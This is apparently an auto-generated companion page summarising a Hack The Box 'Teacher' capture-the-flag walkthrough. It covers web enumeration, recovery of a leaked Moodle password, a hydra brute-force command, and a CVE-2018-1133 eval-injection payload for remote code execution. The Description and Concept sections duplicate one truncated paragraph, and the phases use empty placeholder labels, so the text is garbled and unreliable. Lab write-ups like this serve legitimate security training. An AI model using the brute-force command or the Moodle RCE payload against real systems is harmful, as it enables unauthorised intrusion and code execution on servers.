# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-727EBA140948F5C5`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Teacher/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Teacher/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon /moodle seems like our target and it would redirect to http://teacher.htb/moodle/ And also we can extra information from Wappalyzer The version of LMS is Moodle And by enumerating the web service ,we found http://teacher.htb/moodle/lib/ajax/ And also, I found something wired from /images 5.png seems like a not normal size picture, and when we open it, it would drop the error That means we could not check it directly, so let's check it from the source code of original page. We found it from view-source:http://teacher.htb/gallery.html From the note I know all but the last character of the password to log into something. Or we can use burpsuite Intruder to check them. And we get the password Giovanni:Th4C00lTheacha# By searching the exploits of Moodle, we found Moodle 3.4.1 - Remote Code Execution from exploit-db That means we can use this payload in the quiz creating page Firstly w

## Concept

1,Recon /moodle seems like our target and it would redirect to http://teacher.htb/moodle/ And also we can extra information from Wappalyzer The version of LMS is Moodle And by enumerating the web service ,we found http://teacher.htb/moodle/lib/ajax/ And also, I found something wired from /images 5.png seems like a not normal size picture, and when we open it, it would drop the error That means we could not check it directly, so let's check it from the source code of original page. We found it from view-source:http://teacher.htb/gallery.html From the note I know all but the last character of the password to log into something. Or we can use burpsuite Intruder to check them. And we get the password Giovanni:Th4C00lTheacha# By searching the exploits of Moodle, we found Moodle 3.4.1 - Remote Code Execution from exploit-db That means we can use this payload in the quiz creating page Firstly w

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

burpsuite, netcat, python, file, hydra

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.25 ((Debian))
|_http-title: Blackhat highschool
|_http-server-header: Apache/2.4.25 (Debian)

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
/images               (Status: 301) [Size: 313] [--> http://{target_ip}/images/]
/css                  (Status: 301) [Size: 310] [--> http://{target_ip}/css/]
/manual               (Status: 301) [Size: 313] [--> http://{target_ip}/manual/]
/js                   (Status: 301) [Size: 309] [--> http://{target_ip}/js/]
/javascript           (Status: 301) [Size: 317] [--> http://{target_ip}/javascript/]
/fonts                (Status: 301) [Size: 312] [--> http://{target_ip}/fonts/]
/phpmyadmin           (Status: 403) [Size: 277]
/moodle               (Status: 301) [Size: 313] [--> http://{target_ip}/moodle/]
/server-status        (Status: 403) [Size: 277]
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
Hi Servicedesk,

I forgot the last charachter of my password. The only part I remembered is Th4C00lTheacha.

Could you guys figure out what the last charachter is, or just reset it?

Thanks,
Giovanni

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
python3 -c 'import string; print("\n".join([f"Th4C00lTheacha{c}" for c in string.printable[:-5]]))' > passwords
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
hydra -l Giovanni -P passwords {target_ip} http-post-form "/moodle/login/index.php:anchor=&username=^USER^&password=<REDACTED_SECRET> login"
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
CVE-2018-1133 was a vulnerability that allows any user in the teacher role to get remote code execution through Moodle. The vulnerability is in the part of the code that allows a teacher to define a problem like “What is {x} + {y}?”, and have different x and y for each student. Moodle picks a random x and y, and then gets the answer by calling php’s eval() on the formula input. So if I can poison the input, I can get it to run my code. The post gives the following string that will give execution and bypass filters:

/*{a*/`$_GET[0]`;//{x}}

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Teacher/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Teacher/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
